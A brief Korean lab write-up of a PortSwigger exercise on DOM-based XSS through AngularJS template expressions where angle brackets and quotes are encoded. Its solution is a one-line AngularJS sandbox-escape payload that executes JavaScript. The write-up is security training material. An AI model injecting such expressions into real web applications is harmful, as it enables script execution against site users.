# 꺾쇠괄호와 큰따옴표가 HTML 인코딩된 AngularJS 표현식의 DOM XSS

- 원문: [Lab](https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-angularjs-expression)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

AngularJS 페이지에서 꺾쇠·큰따옴표가 인코딩된다. 앵글러 표현식으로 샌드박스 탈출.

## 풀이

```
{{$on.constructor('alert(1)')()}}
```

## 포인트

- Angular 표현식 `{{ }}`은 꺾쇠 없이 JS 실행 가능.
